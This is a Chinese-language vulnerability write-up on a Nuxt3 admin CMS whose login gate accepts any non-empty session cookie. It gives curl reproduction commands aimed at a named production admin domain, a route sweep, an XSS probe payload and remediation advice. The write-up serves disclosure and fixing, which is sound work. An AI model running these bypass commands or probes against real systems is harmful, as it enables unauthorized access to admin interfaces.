# Nuxt3 后台 CMS：SSR 门禁只校验 `universal-session-id` cookie **存在性** → 任意值进后台 UI 壳

## 原理

后台是 Nuxt3 SSR，登录门禁写在 route middleware 里，实现漏掉了"校验会话有效性"这一步，
只判断 cookie 是否非空：

```ts
// 脆弱实现（等价伪码）
const sid = getCookie(event, 'universal-session-id')
if (!sid) return sendRedirect(event, `/login?redirect=${encodeURIComponent(event.path)}`)
// sid 存在 → 直接渲染页面
```

前端请求器（本文实例为 `universal-fetch-plugin`）会把该 cookie 值原样放进 `pa-user-session`
请求头转发给后端 API（`universal-api.<domain>`）。所以**壳能进、数据进不去**：
页面 SSR 渲染不调用后端、或调用失败只落一块 401 调试面板；真实数据接口仍做严格的
Administrator 会话校验。

影响上限：未认证可见后台全部管理路由与界面结构（导航、页面标题、表单字段、功能面），
**不泄露业务数据、不可写**。定级为 low；若后端数据接口同样只判存在性，则直接升级为高危越权。

> 与同族但不同机制条目的区别：kb#50213 是「页面门控只挡 GET/HEAD，换 POST 即放行」；
> 本条是「GET 也放行，只要带上任一非空 cookie」。两者可叠加探测。

## 识别

- 响应头 `x-powered-by: Nuxt`，HTML 内含 `<script type="application/json" id="__NUXT_DATA__">`
- 无 cookie 访问后台路径 → 302 `location: /login?redirect=<urlencode(path)>`
- 后台常见前缀：`/permissions/*`、`/event-calendar/*`、`/users/*`、`/content/*`

## 复现步骤（零凭据）

```bash
H='https://nice.<domain>'          # 生产后台域（本例 nice.panewslab.com，staging t-nice.panewslab.com 同构）
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C="curl -sk --noproxy '*' --http2 -A \"$UA\""
```

### 1) 基线：无 cookie 被门控

```bash
eval $C -D - -o /dev/null "$H/permissions/roles"
# HTTP/2 302
# location: /login?redirect=%2Fpermissions%2Froles
```

### 2) 核心一击：任意非空 cookie

```bash
eval $C -H 'Cookie: universal-session-id=GARBAGE' \
     -D - -o role.html "$H/permissions/roles"
# HTTP/2 200
# Content-Length: 40494
grep -o '当前角色\|为当前角色配置可访问的页面菜单' role.html | head
```

命中判据：200 + body 数万字节 + 含后台 UI 文案；cookie 值通常会在 SSR 载荷里回显
（本例 `<div class="mt-1 text-xl font-semibold">PA18681-GARBAGE</div>`，可用来确认是"你的值被当真了"）。

### 3) 横扫后台路由（证明系统性问题，不是单页漏挂）

```bash
for p in / /permissions/roles /event-calendar/events /users/administrators /content; do
  printf '%-28s ' "$p"
  eval $C -o /dev/null -w '%{http_code} %{size_download}\n' \
       -H 'Cookie: universal-session-id=GARBAGE' "$H$p"
done
# 期望逐条 200，size 数千~数万字节
```

路由清单可直接从 Nuxt 入口 chunk 提：`grep -oE 'path:"[^"]+"' entry.*.js`（本例提 43 条，实打 39 条全 200）。

### 4) 负控（必做，否则不能称"只判存在性"）

```bash
eval $C -o /dev/null -w 'Foo=bar          → %{http_code}\n' -H 'Cookie: Foo=bar'                     "$H/permissions/roles"   # 期望 302
eval $C -o /dev/null -w 'sid empty        → %{http_code}\n' -H 'Cookie: universal-session-id='         "$H/permissions/roles"   # 期望 302
eval $C -o /dev/null -w 'sid=GARBAGE(2)   → %{http_code}\n' -H 'Cookie: universal-session-id=a'        "$H/permissions/roles"   # 期望 200
```

三行对照才能排除"任意 cookie 都放行"，把结论锁到「该 cookie 非空即放行、不校验取值」。

### 5) 界定影响上限（决定定级）

```bash
# 页面内的数据调用会被转发到后端 API（头名 pa-user-session）
eval $C -H 'Cookie: universal-session-id=GARBAGE' "$H/" -o shell.html
# 观察壳里是否只有 401 调试面板；再直接打后端：
curl -sk --noproxy '*' -i 'https://universal-api.<domain>/users/administrators/me' \
  -H 'pa-user-session: GARBAGE' -H 'pa-content-format: markdown' -H 'pa-read-consistency: strong'
# 期望 HTTP/2 401 {"error":true,"message":"Administrator not found"}
```

补充验证（本例两个都没打穿，记录以免重踩）：

- 反射面：cookie 值设为 `A<svg/onload=x>B`，只进 Nuxt JSON payload 且 `<` 被序列化为 `\u003C`，
  HTML 无原样反射、页面 chunk 无 `v-html`/`innerHTML` → 不构成 output encoding validation。
- 登录换签面：只有 `POST /auth/gsi`（Google GSI）与 `POST /auth/legacy-token-session`；
  后者在 universal-api / universal-api-dev 均 404，前者伪造 idToken 一律 500（API 大面积 500，不可据此判缺陷）。
- 后端直打：`Cookie: universal-session-id=GARBAGE` → 401「No session found in request headers」；
  `PA-User-Session: GARBAGE` → 401「Session not found」；无 CORS 通配。
- 真实低权会话（`administrator=null`）同样 401 → 说明数据面要求的是 Administrator 角色，不是"登录即可"。

## 判据总结

| 观测 | 含义 |
|---|---|
| 无 cookie / 空值 → 302 `/login?redirect=...` | 页面门控存在 |
| 任意非空 `universal-session-id` → 200 + 数万字节后台 HTML | 门禁只判存在性，绕过成立 |
| `Foo=bar` → 302 | 判定键就是该 cookie 名，不是"任意 cookie" |
| 多路由全 200 | 系统性缺陷，非单页面漏挂 |
| 壳内/直连数据 API 401 `Administrator not found` | 影响上限 = UI 壳与路由结构，不泄露数据 |
| 低权真实会话也 401 | 数据面要求 Administrator，不是"有会话就行" |

## 常见失败原因

1. **走了本机代理** —— 会拿到边缘/代理页造成假 200 或假 302。一律 `curl --noproxy '*'`；必要时 `--resolve` 固定源站 IP。
2. 去掉 `--http2` 后状态行不可比；保留 HTTP/2 并核对真实状态码，不要只看 body。
3. 200 但只有几百字节 → 可能是 SPA fallback 或 meta-refresh 门控页，不是绕过。
4. cookie 名写错（写成 `session` / `sessionid` / `sid`）→ 只有精确的项目自定义 cookie 名有效，从登录响应 `Set-Cookie` 或前端 chunk 里抠真实名。
5. 只在 staging 通、生产不通 → 两套同构但版本/中间件不同，需分别复测（本例两套都通）。
6. 想升级为数据读取/会话劫持前先确认数据面鉴权；本例后端是独立的严格校验，强行"升级"只会得到误报。

## 修复建议

- SSR 门禁不要只判 cookie 是否存在；应在服务端调用 `/users/administrators/me`（或等价会话校验）
  拿到有效 Administrator 身份后再渲染，否则统一 302/401。
- 统一 `/api/*` 与页面路由的鉴权实现，避免"前端门禁放过、数据接口拦住"的分裂。
- 无状态的假 cookie 不应被当作会话证据；会话表里查不到即拒绝，不做"非空即通过"。
